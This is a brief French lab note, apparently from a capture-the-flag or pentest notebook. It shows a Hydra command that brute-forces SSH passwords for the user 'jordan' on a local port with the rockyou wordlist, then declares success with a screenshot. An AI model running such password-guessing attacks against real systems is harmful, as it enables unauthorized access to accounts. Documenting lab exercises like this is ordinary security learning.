---
icon: terminal
---

# Force brute - SSH (hydra)

1. Lancez une attaque par force brute avec **Hydra** :

```bash
hydra -l jordan -P /chemin/vers/wordlists/rockyou.txt ssh://127.0.0.1 -s 2222 -t 15
```

3. Pwned : )

<figure><img src="../../.gitbook/assets/Pasted image 20230809191938.png" alt=""><figcaption></figcaption></figure>
